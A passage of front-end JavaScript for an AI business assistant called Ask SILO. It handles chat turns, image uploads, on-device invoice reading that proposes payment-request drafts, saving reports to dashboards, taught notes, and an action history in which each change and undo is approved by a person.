    // A question that failed with no answer stays in `history` so "Try again"
    // can resend it. Typing something else instead is the user abandoning it,
    // and it must come out before the new question goes up -- otherwise the
    // request carries two consecutive user turns and Ask SILO can answer the
    // abandoned one, or blend it into the answer to this one. Guarded on
    // identity, not position, so it can only ever remove the exact entry that
    // went unanswered. That identity check is the ACTUAL protection: the
    // `unansweredEntry = null` assignments elsewhere are belt-and-braces with
    // no observable behaviour of their own (mutation-tested -- removing one
    // fails nothing, because once an assistant turn lands the stale reference
    // can no longer BE the last entry). Do not drop the identity check on the
    // grounds that the clearing covers it; it is the other way round.
    if (unansweredEntry && history[history.length - 1] === unansweredEntry) {
      history.pop();
      // Its "Try again" button now refers to a question that is no longer in
      // the conversation, so it would resend THIS one under that bubble.
      root.querySelectorAll('#log .ac-retry-btn').forEach((b) => { b.disabled = true; });
    }
    unansweredEntry = null;
    lastFailedRequestId = null;

    el('input').value = '';
    el('input').style.height = 'auto';
    const entry = { role: 'user', content: text };
    // Product Concepts: imageUrls rides alongside content as
    // a sibling field (content itself stays plain text everywhere else in
    // this file -- rendering, save-report question text, etc. all assume a
    // string). The edge function turns this into real image content blocks
    // only for entries that carry it.
    if (images.length) entry.imageUrls = images;
    // Armed by the "Revise…" card action -- binds this message to a
    // specific concept so the model revises it rather than treating the
    // request as a new idea.
    if (pendingConceptId) entry.conceptId = pendingConceptId;
    history.push(entry);
    saveHistoryToSession();
    renderMessage({ role: 'user', content: text, images });
    clearPendingImages();
    clearPendingConcept();
    await askSilo();
  }

  // Product Concepts reference image upload. Mirrors the sample-images
  // upload pattern in v2/products.html (same bucket shape, different
  // bucket/folder).
  function renderPendingImages() {
    const box = el('pendingImages');
    if (!pendingImages.length) { box.hidden = true; box.innerHTML = ''; return; }
    box.hidden = false;
    box.innerHTML = pendingImages.map((img, i) => `
      <div class="ac-img-chip">
        <img src="${esc(img.url)}" alt="${esc(img.name)}">
        <button type="button" class="ac-img-remove" data-idx="${i}" title="Remove">✕</button>
      </div>`).join('');
  }

  function clearPendingImages() {
    pendingImages = [];
    renderPendingImages();
  }

  // The offer above the message box. One press, no model, same card.
  el('waiting').addEventListener('click', async (ev) => {
    const btn = ev.target.closest('[data-send-waiting]');
    if (!btn) return;
    btn.classList.add('is-busy');
    btn.disabled = true;
    try {
      await startWaitingAction({ capability: btn.dataset.capability, target: btn.dataset.sendWaiting });
    } catch (error) {
      setStatus(String(error?.message || error), 'neg', 7000);
    } finally {
      btn.classList.remove('is-busy');
      btn.disabled = false;
    }
  });

  el('pendingImages').addEventListener('click', (e) => {
    const btn = e.target.closest('.ac-img-remove');
    if (!btn) return;
    pendingImages.splice(Number(btn.dataset.idx), 1);
    renderPendingImages();
  });

  // ---- A document dropped in the chat ------------------------------------
  // SILO reads it HERE, on this device, with the same reader Request Manager
  // uses -- no upload to a model, no AI charge, and the same suggestions a
  // person would get on the form. Then it offers to open the real form with
  // those fields already in it. It does not create a payment request behind
  // anybody's back: the document still has to be attached and submitted on
  // the page that owns that work, by a person.
  const pendingInvoices = new Map();
  function isInvoiceDocument(file) {
    return file && (file.type === 'application/pdf' || /\.pdf$/i.test(file.name || ''));
  }

  async function proposeInvoiceFiling(file) {
    try {
      setStatus('Reading that document on this device…', 'info', 4000);
      const { readDocumentOnDevice } = await import('./payment-request2-reader-browser.js');
      const read = await readDocumentOnDevice(file);
      const suggestion = read?.suggestion || {};
      const money = suggestion.amount_due != null
        ? `${suggestion.currency || ''} ${suggestion.amount_due}`.trim()
        : null;
      const facts = [
        suggestion.vendor_name ? `Payee ${suggestion.vendor_name}` : 'Payee not clear in the document',
        suggestion.invoice_number ? `Invoice ${suggestion.invoice_number}` : null,
        money ? `Amount ${money}` : 'Amount not clear',
        suggestion.due_date ? `Due ${suggestion.due_date}` : null,
      ].filter(Boolean).join(' · ');

      // The proposal row: approved by a person, settled when the draft is
      // actually saved, so the audit has no hole where a local action was.
      const { data: proposed, error } = await sb.from('silo_action_requests').insert({
        company_entity_id: identity.companyId,
        capability: 'file_invoice_as_payment_request',
        title: `Open a payment request for ${suggestion.vendor_name || file.name}`,
        detail: { file_name: file.name, suggestion, warnings: suggestion.warnings || [] },
        target_table: 'payment_requests',
        requested_by: identity.userId,
      }).select('id').maybeSingle();
      if (error) throw new Error(error.message);

      pendingInvoices.set(proposed.id, { file, suggestion });
      renderMessage({
        role: 'assistant',
        content: `I read **${file.name}** on this device. ${
          (suggestion.warnings || []).length
            ? `${(suggestion.warnings || [])[0]} `
            : ''
        }Nothing is filed yet.`,
        actions: [{
          id: proposed.id,
          capability: 'file_invoice_as_payment_request',
          title: `Open a payment request for ${suggestion.vendor_name || file.name}`,
          facts: `${facts} · the document goes with it · you submit it in Request Manager`,
        }],
      });
      setStatus('', 'info', 1);
    } catch (error) {
      setStatus(`That document could not be read here: ${error?.message || error}. You can still start it in Request Manager.`, 'neg', 7000);
    }
  }

  // Approving the filing: save the draft the real form resumes, with the
  // document attached, then hand the person that form. The draft store is
  // this device's, which is where Request Manager keeps drafts -- so this
  // lands exactly where it would have had they started there.
  async function approveInvoiceFiling(id) {
    const pending = pendingInvoices.get(id);
    const card = actionCardEl(id);
    card?.classList.add('is-busy');
    try {
      if (!pending) throw new Error('That document is no longer on this page. Drop it again.');
      const { error: approveError } = await sb.rpc('silo_action_approve', { p_id: id, p_detail: null });
      if (approveError) throw new Error(approveError.message);

      const [{ saveDraft }, core] = await Promise.all([
        import('./payment-request2-drafts.js'),
        import('./payment-request2-core.js'),
      ]);
      const fields = Object.fromEntries(core.FIELD_NAMES.map((k) => [k,
        k === 'requester_email' ? (session?.user?.email || '') : k === 'currency' ? 'USD' : '']));
      const applied = core.applySuggestions(fields, pending.suggestion);
      const draft = {
        id: crypto.randomUUID(), revision: 0, status: 'draft',
        fields: applied.fields, files: [{ id: crypto.randomUUID(), name: pending.file.name, type: pending.file.type, blob: pending.file }],
        poNames: [], primaryId: '', appliedPos: [], applied: applied.applied,
        suggestion: pending.suggestion, reviewed: false,
      };
      draft.primaryId = draft.files[0].id;
      await saveDraft(`${identity.companyId}:${identity.userId}`, draft);
      await sb.rpc('silo_action_settle_local', {
        p_id: id, p_outcome: 'ok', p_evidence: draft.id, p_result: { draft_id: draft.id, file_name: pending.file.name }, p_error: null,
      });
      pendingInvoices.delete(id);
      settleCard(id, {
        kind: 'ok',
        title: 'Ready in Request Manager.',
        detail: 'The fields are filled in and the document is attached. Check them and submit it there.',
      });
      const link = document.createElement('div');
      link.className = 'ac-action-acts';
      link.innerHTML = '<a class="ac-save-btn" href="purchase_request2.html">Open Request Manager</a>';
      actionCardEl(id)?.appendChild(link);
    } catch (error) {
      try {
        await sb.rpc('silo_action_settle_local', { p_id: id, p_outcome: 'error', p_evidence: null, p_result: null, p_error: String(error?.message || error).slice(0, 2000) });
      } catch { /* the proposal expires on its own */ }
      settleCard(id, { kind: 'failed', title: 'Not filed.', detail: String(error?.message || error) });
    }
  }

  // What the picker offers, and what the attach button says it takes. Called
  // once the flag has been read, so the file dialog cannot offer a PDF in a
  // workspace where dropping one would go nowhere.
  function applyAttachmentMode() {
    const input = el('fileAttach');
    if (!input) return;
    input.setAttribute('accept', actionsEnabled ? DOCUMENT_ACCEPT : IMAGE_ACCEPT);
    const btn = el('btnAttach');
    if (btn) {
      btn.title = actionsEnabled
        ? 'Attach a reference image, or drop an invoice'
        : 'Attach a reference image';
    }
  }

  el('btnAttach').addEventListener('click', () => el('fileAttach').click());

  async function handleIncomingFiles(files) {
    if (!files.length) return;
    const attachBtn = el('btnAttach');
    attachBtn.classList.add('is-busy');
    try {
      // A dropped document is a document, not a reference image: it goes to
      // the record it belongs to. One at a time, on purpose -- a person
      // reviews one card, not a queue of them.
      const documents = files.filter(isInvoiceDocument);
      // Off, or a flag SILO could not read: the document is not read, not
      // uploaded anywhere, and the person is pointed at the page that owns
      // the work. Failing closed is the point -- the reader runs on this
      // device, but what it opens is a payment request.
      if (documents.length && !actionsEnabled) {
        setStatus('SILO cannot read documents in this workspace yet. Start the payment request in Request Manager and attach the file there.', 'warn', 7000);
      }
      if (actionsEnabled) {
        for (const file of documents.slice(0, 1)) await proposeInvoiceFiling(file);
        if (documents.length > 1) {
          setStatus('One document at a time -- the first is on a card above. Drop the next after you have dealt with it.', 'warn', 6000);
        }
      }
      for (const file of files.filter((f) => !isInvoiceDocument(f))) {
        const path = `concepts/${crypto.randomUUID()}/${file.name}`;
        const { error } = await sb.storage.from(CONCEPT_IMAGE_BUCKET).upload(path, file, { upsert: false });
        if (error) { setStatus('Image upload failed: ' + error.message, 'neg', 4000); continue; }
        const { data: pub } = sb.storage.from(CONCEPT_IMAGE_BUCKET).getPublicUrl(path);
        pendingImages.push({ url: pub.publicUrl, name: file.name });
      }
      renderPendingImages();
    } finally {
      attachBtn.classList.remove('is-busy');
      el('fileAttach').value = '';
    }
  }

  el('fileAttach').addEventListener('change', async () => {
    await handleIncomingFiles(Array.from(el('fileAttach').files || []));
  });

  // Dropping a file on the chat. Without a handler the browser OPENS the
  // dropped file and the person loses the conversation, so the drop is always
  // taken -- what happens to it is the same decision as the picker's, and a
  // PDF in a workspace that is off is refused with the same line.
  const dropTarget = root.querySelector('.ac-card') || document.body;
  ['dragenter', 'dragover'].forEach((kind) => {
    dropTarget.addEventListener(kind, (e) => {
      if (!Array.from(e.dataTransfer?.types || []).includes('Files')) return;
      e.preventDefault();
      dropTarget.classList.add('is-dropping');
    });
  });
  ['dragleave', 'dragend'].forEach((kind) => {
    dropTarget.addEventListener(kind, () => dropTarget.classList.remove('is-dropping'));
  });
  dropTarget.addEventListener('drop', async (e) => {
    const files = Array.from(e.dataTransfer?.files || []);
    if (!files.length) return;
    e.preventDefault();
    dropTarget.classList.remove('is-dropping');
    await handleIncomingFiles(files);
  });

  el('btnSend').addEventListener('click', () => sendMessage(el('input').value));
  el('input').addEventListener('keydown', (e) => {
    if (e.key === 'Enter' && !e.shiftKey) {
      e.preventDefault();
      sendMessage(el('input').value);
    }
    // Back out of a "Revise…" binding without sending anything.
    if (e.key === 'Escape') clearPendingConcept();
  });
  el('input').addEventListener('input', function () {
    this.style.height = 'auto';
    this.style.height = Math.min(120, this.scrollHeight) + 'px';
  });
  el('log').addEventListener('click', (e) => {
    const catTab = e.target.closest('.ac-prompt-cat');
    if (catTab) {
      filterPromptCategory(catTab.dataset.cat || 'all');
      return;
    }
    const copyBtn = e.target.closest('.ac-prompt-copy');
    if (copyBtn?.dataset.q) {
      e.preventDefault();
      const q = copyBtn.dataset.q;
      const wf = copyBtn.dataset.workflow;
      if (wf && WORKFLOWS[wf]) setWorkflow(wf);
      else setWorkflow(null);
      el('input').value = q;
      el('input').dispatchEvent(new Event('input', { bubbles: true }));
      el('input').focus();
      setStatus('Prompt copied — edit if you like, then Send.', 'info', 3500);
      return;
    }
    const suggestion = e.target.closest('.ac-suggestion');
    if (suggestion?.dataset.q) {
      if (suggestion.dataset.workflow === 'product_concept') setWorkflow('product_concept');
      sendMessage(suggestion.dataset.q);
      return;
    }
    const retry = e.target.closest('.ac-retry-btn');
    if (retry) { retry.disabled = true; retryAsk(); return; }
    const saveBtn = e.target.closest('.ac-save-btn');
    if (saveBtn) saveReport(saveBtn);
  });

  // Save flow: dialog asks for a name and whether this is a shared company
  // report or a personal one ("My reports", visibility=private) -- see the
  // dialog markup above for why the split exists.
  let pendingSave = null;
  let saveInFlight = false;

  function saveReport(btn) {
    const ctx = saveContexts.get(Number(btn.dataset.saveId));
    if (!ctx || saveInFlight) return;
    pendingSave = { ctx, btn };
    const defaultTitle = ctx.question.length > 70 ? ctx.question.slice(0, 67) + '…' : ctx.question;
    el('saveDialogName').value = defaultTitle;
    root.querySelector('input[name="saveVisibility"][value="company"]').checked = true;
    el('saveDialogDashboard').value = '';
    el('saveDialogNewDashWrap').hidden = true;
    el('btnConfirmSave').textContent = 'Save';
    el('saveDialogPartsWrap').hidden = ctx.parts.length < 2;
    el('saveDialogRelative').checked = true;
    el('saveDialogPartsNote').textContent = ctx.verified
      ? 'Each result stays a separate dataset. Uncheck any you don’t need.'
      : 'This answer does not record which queries succeeded. Review the results before keeping more.';
    el('saveDialogParts').innerHTML = ctx.parts.map(p =>
      `<label class="ac-save-vis-opt"><input type="checkbox" value="${p.index}" ${ctx.verified || p === ctx.parts.at(-1) ? 'checked' : ''} />
      <span><strong>${esc(p.title)}</strong><small>${esc(ctx.queries[p.index].replace(/\s+/g, ' ').slice(0, 115))}</small></span></label>`).join('');
    updateSaveParts();
    el('saveDialogBackdrop').classList.add('open');
    el('saveDialogName').focus();
    el('saveDialogName').select();
    loadDashboardTargets();
  }

  function updateSaveParts() {
    if (!pendingSave) return;
    const { ctx } = pendingSave;
    const selected = new Set([...el('saveDialogParts').querySelectorAll('input:checked')].map(x => Number(x.value)));
    pendingSave.parts = ctx.parts.filter(part => selected.has(part.index));
    const sql = pendingSave.parts.map(part => ctx.queries[part.index]);
    const F = window.SiloReportDateFreeze;
    const info = F?.inspect(sql, []);
    const plan = info?.frozen ? F.parameterize(sql) : null;
    const freezeWrap = el('saveDialogFreezeWrap');
    pendingSave.relative = plan?.queries ? plan : null;
    freezeWrap.hidden = !pendingSave.relative;
    if (pendingSave.relative) {
      el('saveDialogFreezeNote').textContent = `Fixed dates: ${info.from} → ${info.to}. Adjustable dates open on a window of the same length ending yesterday.`;
    }
    el('btnConfirmSave').disabled = saveInFlight || !sql.length;
  }
  el('saveDialogParts').addEventListener('change', updateSaveParts);

  // Only dashboards this user could actually add a widget to -- the RLS
  // update policy is creator-or-exec, so offering someone else's dashboard
  // would just fail on arrival. Failures here are silent: the dropdown
  // stays hidden and saving still works, because adding to a dashboard is
  // a bonus step, not part of saving a report.
  async function loadDashboardTargets() {
    const wrap = el('saveDialogDashWrap');
    const sel = el('saveDialogDashboard');
    try {
      const { data, error } = await sb.from('dashboards_v')
        .select('id, name, created_by, company_entity_id').order('updated_at', { ascending: false });
      if (error) { wrap.hidden = true; return; }
      // A SILO board (no company) is read-only to everyone, execs included.
      const mine = (data || []).filter(d => d.company_entity_id
        && (isExecOrOwner || d.created_by === session?.user?.id));
      sel.innerHTML = `<option value="">Just save it — don't add to a dashboard</option>`
        + mine.map(d => `<option value="${esc(d.id)}">${esc(d.name)}</option>`).join('')
        + `<option value="__new__">＋ New dashboard…</option>`;
      wrap.hidden = false;
    } catch { wrap.hidden = true; }
  }

  function closeSaveDialog() {
    if (saveInFlight) return;
    el('saveDialogBackdrop').classList.remove('open');
    pendingSave = null;
  }

  async function confirmSave() {
    if (saveInFlight || !pendingSave?.parts?.length || el('btnConfirmSave').disabled) return;
    const title = el('saveDialogName').value.trim();
    if (!title) { el('saveDialogName').focus(); return; }
    const visibility = root.querySelector('input[name="saveVisibility"]:checked')?.value === 'private'
      ? 'private' : 'company';
    const { ctx, btn, parts } = pendingSave;
    // The rewrite, when it was offered AND left ticked. Anything else
    // saves exactly what ran, which is the existing behaviour.
    const plan = pendingSave.relative && el('saveDialogRelative')?.checked
      ? pendingSave.relative : null;
    saveInFlight = true;
    el('btnConfirmSave').disabled = true;
    const { data: saved, error } = await sb.from('silo_chat_saved_reports').insert({
      title,
      question: ctx.question,
      answer: ctx.answer,
      queries_run: plan ? plan.queries : parts.map(part => ctx.queries[part.index]),
      parameters: plan ? plan.parameters : null,
      columns_metadata: parts.length > 1 ? { _queries: parts.map((part, index) => ({ ...part, index })) } : null,
      visibility,
      // Explicit rather than leaning on the column default: this row's
      // provenance is the point now that the table serves several
      // authoring surfaces.
      source: 'ask_silo',
    }).select('id').single();
    if (error) {
      saveInFlight = false;
      updateSaveParts();
      setStatus('Could not save report: ' + error.message, 'neg', 4000);
      return;
    }

    // ── Optional second step: put it on a dashboard ────────────────────
    // The report is already saved at this point, so nothing below can lose
    // the user's work -- a failure here degrades to "saved, not added".
    const target = el('saveDialogDashboard').value;
    let dashboardId = target && target !== '__new__' ? target : null;

    if (target === '__new__') {
      const name = (el('saveDialogNewDashName').value || '').trim() || title;
      const { data: dash, error: dErr } = await sb.from('dashboards')
        .insert({ name, description: null, visibility }).select('id').single();
      if (dErr) {
        saveInFlight = false;
        el('btnConfirmSave').disabled = false;
        setStatus(`Report saved, but the dashboard could not be created: ${dErr.message}`, 'neg', 6000);
        closeSaveDialog();
        return;
      }
      dashboardId = dash.id;
    }

    saveInFlight = false;
    el('btnConfirmSave').disabled = false;
    btn.disabled = true;
    btn.textContent = 'Saved ✓';
    closeSaveDialog();

    if (dashboardId) {
      // Hand off rather than build the widget here. The dashboard page owns
      // profiling the returned columns and recommending a visual, and it
      // should stay the only place that does -- duplicating it would mean
      // a v2 page importing /v3/ code and two recommendation paths to keep
      // in step.
      setStatus('Saved. Opening the dashboard…', 'pos', 4000);
      window.location.href = `/v3/dashboard.html?id=${encodeURIComponent(dashboardId)}`
        + `&edit=1&add_report=${encodeURIComponent(saved.id)}`;
      return;
    }
    setStatus(visibility === 'private' ? 'Saved to My reports.' : 'Saved to Company reports.', 'pos', 3500);
  }

  el('saveDialogDashboard').addEventListener('change', (e) => {
    const isNew = e.target.value === '__new__';
    el('saveDialogNewDashWrap').hidden = !isNew;
    if (isNew) { el('saveDialogNewDashName').value = el('saveDialogName').value; el('saveDialogNewDashName').focus(); }
    // Say what the button will do. A redirect the user did not expect reads
    // as the page losing their chat.
    el('btnConfirmSave').textContent = e.target.value ? 'Save & open dashboard' : 'Save';
  });

  el('btnConfirmSave').addEventListener('click', confirmSave);
  el('btnCancelSave').addEventListener('click', closeSaveDialog);
  el('saveDialogBackdrop').addEventListener('click', (e) => {
    if (e.target.id === 'saveDialogBackdrop' || e.target.closest('#btnCloseSaveDialog')) closeSaveDialog();
  });
  el('saveDialogName').addEventListener('keydown', (e) => {
    if (e.key === 'Enter') { e.preventDefault(); confirmSave(); }
    if (e.key === 'Escape') closeSaveDialog();
  });
  // Nothing on this page turns the concept mode on any more. The header lost
  // its "New concept" button (Blake 2026-12-06: "Product stuidio and new
  // concept should remove from ask silo tabs") and the offer under an answer
  // went the same way (Blake 2026-12-07: "concept card flow should go away").
  // It still EXITS cleanly, which is what this listener is for: a mode left on
  // in this tab is restored from sessionStorage with its banner, and Exit
  // turns it off. setWorkflow already tolerates the absent button.
  el('btnExitConceptMode').addEventListener('click', () => setWorkflow(null));

  el('btnNewChat').addEventListener('click', () => {
    // Starting a new chat while an answer is in flight used to leave that
    // request running: it came back a minute later and was appended to the
    // conversation that had replaced it. Bumping the generation makes the
    // in-flight reply stale; aborting stops it arriving at all.
    conversationGeneration++;
    activeTurn?.controller.abort();
    activeTurn = null;
    lastFailedRequestId = null;
    removeTyping();
    el('btnSend').disabled = false;
    history = [];
    conversationId = null;
    clearHistorySession();
    setWorkflow(null);
    mountEmptyState();
  });

  // ── Taught notes modal ────────────────────────────────────────────────
  async function loadNotes() {
    const list = el('notesList');
    list.innerHTML = `<div class="ac-notes-empty">Loading…</div>`;
    const { data, error } = await sb
      .from('silo_chat_notes_v')
      .select('id, note, category, created_at, created_by_name, effective_until, is_expired')
      .order('created_at', { ascending: false });
    if (error) {
      list.innerHTML = `<div class="ac-notes-empty">Couldn't load notes: ${esc(error.message)}</div>`;
      return;
    }
    renderNotes(data || []);
  }

  function noteItemHtml(n) {
    // An expired strategy note is still shown -- dropping it would erase
    // context -- but it must LOOK expired. Ask SILO treats it the same way:
    // prior direction, never acted on as current.
    const badges = [];
    if (n.effective_until) {
      badges.push(`<span class="ac-pill ac-pill--horizon">through ${esc(n.effective_until)}</span>`);
    }
    if (n.is_expired) badges.push(`<span class="ac-pill ac-pill--expired">Expired</span>`);
    return `
      <div class="ac-note-item${n.is_expired ? ' ac-note-item--expired' : ''}" data-id="${esc(n.id)}">
        <div>
          <div class="ac-note-item-text">${esc(n.note)}</div>
          ${badges.length ? `<div class="ac-note-badges">${badges.join('')}</div>` : ''}
          <div class="ac-note-item-meta">${esc(n.created_by_name || 'Unknown')} · ${new Date(n.created_at).toLocaleDateString()}</div>
        </div>
        ${canManageNotes ? `<button class="ac-note-delete" type="button" title="Remove">✕</button>` : ''}
      </div>`;
  }

  function notesSectionHtml(title, items, emptyHint, hint) {
    return `
      <div class="ac-notes-section">
        <h4 class="ac-notes-section-title">${esc(title)}</h4>
        ${hint ? `<div class="ac-notes-section-hint">${esc(hint)}</div>` : ''}
        ${items.length ? items.map(noteItemHtml).join('') : `<div class="ac-notes-empty">${esc(emptyHint)}</div>`}
      </div>`;
  }

  // Brand identity (tagline, voice, positioning -- foundational, reads as
  // one cohesive description) is kept visually separate from ad hoc
  // corrections like "Pin of Month is a one-time drop" -- same split the
  // edge function uses when assembling the system prompt.
  function renderNotes(notes) {
    const brand = notes.filter(n => n.category === 'brand');
    const strategy = notes.filter(n => n.category === 'strategy');
    const general = notes.filter(n => n.category !== 'brand' && n.category !== 'strategy');

    // Strategy is sorted current-first: an expired note is history and
    // should not sit above direction that still holds.
    strategy.sort((a, b) => (a.is_expired === b.is_expired) ? 0 : (a.is_expired ? 1 : -1));

    el('notesList').innerHTML =
      notesSectionHtml('Brand & voice', brand,
        canManageNotes ? 'No brand context trained yet — add one below.' : 'No brand context trained yet.',
        'Identity and voice — tagline, positioning, personality. Shapes how answers sound.') +
      notesSectionHtml('Strategy', strategy,
        canManageNotes ? 'No direction set — add one below.' : 'No direction set yet.',
        'Direction the business has decided on. This is the one kind of training that shapes what SILO proposes, not just how it reads numbers — a stated decision counts as evidence even where history does not support it yet.') +
      notesSectionHtml('Corrections', general,
        canManageNotes ? 'Nothing trained yet — add one below.' : 'Nothing trained yet.',
        'Specific facts no query could derive, e.g. how to read an unusual SKU.');

    el('notesAddArea').innerHTML = canManageNotes
      ? `<div class="ac-notes-add">
          <textarea id="newNoteText" rows="2" placeholder="Train Ask SILO on something it should always account for…"></textarea>
          <div class="ac-notes-add-actions">
            <select id="newNoteCategory">
              <option value="general">General correction</option>
              <option value="brand">Brand &amp; voice</option>
              <option value="strategy">Strategy</option>
            </select>
            <span class="ac-note-date-wrap" id="newNoteUntilWrap" hidden>
              <label for="newNoteUntil" class="ac-report-count">through</label>
              <input type="date" id="newNoteUntil" />
            </span>
            <button class="bcn-btn bcn-btn--primary" type="button" id="btnAddNote">Train</button>
          </div>
        </div>`
      : `<div class="ac-notes-readonly-hint">Only execs/owner can add or remove Ask SILO's training.</div>`;
  }

  async function addNote() {
    const textEl = el('newNoteText');
    const note = textEl.value.trim();
    if (!note) return;
    const picked = el('newNoteCategory')?.value;
    const category = (picked === 'brand' || picked === 'strategy') ? picked : 'general';
    // Only strategy notes take a horizon -- a date on a fact would expire
    // something that is still true.
    const effective_until = (category === 'strategy' && el('newNoteUntil')?.value) || null;
    el('btnAddNote').disabled = true;
    const { error } = await sb.from('silo_chat_notes').insert({ note, category, effective_until });
    if (error) {
      setStatus('Could not save training: ' + error.message, 'error', 4000);
      el('btnAddNote').disabled = false;
      return;
    }
    textEl.value = '';
    await loadNotes();
  }

  async function deleteNote(id) {
    const { error } = await sb.from('silo_chat_notes').delete().eq('id', id);
    if (error) { setStatus('Could not remove training: ' + error.message, 'error', 4000); return; }
    await loadNotes();
  }

  function openNotesModal() {
    el('notesBackdrop').classList.add('open');
    loadNotes();
  }
  function closeNotesModal() {
    el('notesBackdrop').classList.remove('open');
  }

  // ── What SILO has done ────────────────────────────────────────────────
  // One list of every card that settled, read through silo_action_history().
  // It is a FUNCTION and not a view because whether a change can still be put
  // back is a live read of the record itself, as the caller, so a record this
  // person cannot see offers no undo. The page knows nothing about purchase
  // orders or tasks: every label on a row comes from the capability's own
  // declaration, the same data that made set_po_status a row rather than code.
  //
  // Blake, 2026-12-07, on how far back it goes: everything, with a 30-day
  // default filter. Nothing is ever deleted.
  let _history = [];
  const _histFilter = { mine: false, failed: false, via: null, days: 30 };

  function historyOpen() { return el('historyBackdrop')?.classList.contains('open') === true; }

  async function loadActionHistory() {
    if (!historyOpen()) return;
    const body = el('historyBody');
    if (!body) return;
    const since = _histFilter.days
      ? new Date(Date.now() - _histFilter.days * 86400000).toISOString()
      : null;
    try {
      const { data, error } = await sb.rpc('silo_action_history', { p_since: since, p_limit: 200 });
      if (error) throw error;
      _history = Array.isArray(data) ? data : [];
    } catch (error) {
      _history = [];
      body.innerHTML = `<div class="ac-hist-empty">${esc(String(error?.message || error))}</div>`;
      return;
    }
    renderHistory();
  }

  function renderHistory() {
    const body = el('historyBody');
    const bar = el('historyFilters');
    if (!body || !bar) return;
    // The app pills are the apps that actually appear in this workspace's own
    // history, so there is never a filter for something it has never used.
    const apps = Array.from(new Set(_history.map((r) => r.via).filter((v) => v && v !== 'SILO')));
    const pill = (label, pressed, attrs) =>
      `<button type="button" class="bcn-pill" aria-pressed="${pressed ? 'true' : 'false'}" ${attrs}>${esc(label)}</button>`;
    bar.innerHTML = [
      pill('Everything', !_histFilter.mine && !_histFilter.failed && !_histFilter.via, 'data-hist-clear="1"'),
      pill('Only mine', _histFilter.mine, 'data-hist-toggle="mine"'),
      pill('Failed', _histFilter.failed, 'data-hist-toggle="failed"'),
      ...apps.map((a) => pill(a, _histFilter.via === a, `data-hist-app="${esc(a)}"`)),
      pill(_histFilter.days ? 'Last 30 days' : 'Everything ever', !!_histFilter.days, 'data-hist-toggle="days"'),
    ].join('');

    const mine = session?.user?.id || null;
    const rows = _history.filter((r) => {
      if (_histFilter.mine && r.approved_by !== mine) return false;
      if (_histFilter.failed && !['failed', 'unknown', 'partial'].includes(r.status)) return false;
      if (_histFilter.via && r.via !== _histFilter.via) return false;
      return true;
    });
    if (!rows.length) {
      body.innerHTML = `<div class="ac-hist-empty">${_history.length
        ? 'Nothing matches those filters.'
        : 'Nothing has run yet. Every action that changes something will be listed here.'}</div>`;
      return;
    }
    body.innerHTML = `<table class="ac-hist"><thead><tr>
        <th>What happened</th><th>Where</th><th>Approved</th><th>Outcome</th><th></th>
      </tr></thead><tbody>${rows.map(historyRowHtml).join('')}</tbody></table>`;
  }

  // What a row says in its last column, in one word the page can show without
  // knowing what any capability is. The state comes from the database, which
  // read the record: the page never decides that an undo is honest.
  const UNDO_WHY = {
    changed_since: 'Changed since · no undo',
    outside: 'Cannot be undone',
    local: 'Nothing in SILO changed',
    nothing: 'Nothing changed',
  };

  function historyRowHtml(r) {
    const when = r.settled_at || r.approved_at;
    const stamp = when ? new Date(when).toLocaleString(undefined,
      { month: 'short', day: 'numeric', hour: '2-digit', minute: '2-digit' }) : '';
    const outcome = r.status === 'done' ? ['Done', 'pos']
      : r.status === 'partial' ? [`${r.records_changed} of ${r.records}`, 'ac-warn']
        : r.status === 'unknown' ? ['Unknown', 'ac-warn'] : ['Refused', 'neg'];
    // One line per record, with what it held and what it holds now, so a count
    // is never shown without the records behind it.
    const lines = Array.isArray(r.rows) ? r.rows : [];
    const rowsHtml = lines.length
      ? `<ul class="ac-hist-rows">${lines.map((row) => `<li><span>${esc(String(row.record ?? ''))}</span><span>${
        esc(String(row.was ?? 'not set'))} → ${esc(String(row.becomes ?? ''))}${
        row.status === 'done' ? '' : ' · not changed'}</span></li>`).join('')}</ul>`
      : '';
    const act = r.undo_state === 'reversible'
      ? `<button type="button" class="bcn-btn bcn-btn--ghost" data-hist-undo="${esc(r.id)}">Undo${
        r.undo_records > 1 ? ` all ${r.undo_records}` : ''}</button>`
      : `<span class="bcn-pill">${esc(UNDO_WHY[r.undo_state] || 'Cannot be undone')}</span>`;
    return `<tr data-hist-row="${esc(r.id)}">
      <td>${esc(r.title || r.what || 'An action')}${rowsHtml}</td>
      <td class="ac-hist-where">${esc(r.via || 'SILO')}${r.noun ? ` · ${esc(r.noun)}` : ''}</td>
      <td class="ac-hist-when">${esc(stamp)}</td>
      <td><span class="bcn-pill ${outcome[1] === 'ac-warn' ? 'ac-pill-warn' : `bcn-pill--${outcome[1]}`}">${esc(outcome[0])}</span></td>
      <td>${act}</td>
    </tr>`;
  }

  // Undo PROPOSES. The database writes a reversing card -- one row per record
  // SILO moved and that still holds what SILO wrote, carrying the value SILO
  // recorded it held -- and that card is then approved like any other, through
  // the same per-record authority gate and the same RLS. Nothing is put back
  // by pressing this.
  async function undoAction(id) {
    const btn = root.querySelector(`[data-hist-undo="${CSS.escape(id)}"]`);
    if (btn) btn.disabled = true;
    try {
      const { data, error } = await sb.rpc('silo_action_undo', { p_action_id: id });
      if (error) throw error;
      const newId = data?.action_id;
      if (!newId) throw new Error('SILO could not prepare that undo.');
      const card = await readProposedCard(newId);
      closeHistoryModal();
      renderMessage({
        role: 'assistant',
        content: `Nothing is put back yet. ${data.records} ${data.records === 1 ? 'record is' : 'records are'} on the card below${
          data.skipped ? `, and ${data.skipped} ${data.skipped === 1 ? 'is' : 'are'} left alone because ${data.skipped === 1 ? 'it has' : 'they have'} moved since` : ''}.`,
        actions: card ? [card] : [],
      });
      setStatus('Undo is on a card, waiting on you.', 'warn', 4000);
    } catch (error) {
      // The database refuses an undo it cannot make honest, and says which:
      // nothing of SILO's to put back, a record somebody has moved since, or
      // an undo of that card already open. The message is shown as it came.
      const msg = String(error?.message || error).replace(/^[a-z_]+:\s*/, '');
      setStatus(msg, 'neg', 8000);
      if (btn) btn.disabled = false;
    }
  }

  // The reversing card, read back as a card. Every value on it was written by
  // the database; the browser only reads it, because `was` and `becomes` are
  // deliberately not writable from here.
  async function readProposedCard(id) {
    const { data: row, error } = await sb.from('silo_action_requests')
      .select('id, capability, title, detail, status').eq('id', id).maybeSingle();
    if (error || !row) return null;
    const { data: targets } = await sb.from('silo_action_request_targets')
      .select('label, becomes, target_id').eq('action_id', id).order('created_at');
    const list = Array.isArray(targets) ? targets : [];
    return {
      id: row.id,
      capability: row.capability,
      kind: 'record_write',
      title: row.title,
      what: list.length === 1 ? (list[0].label || row.detail?.record || null) : `${list.length} records`,
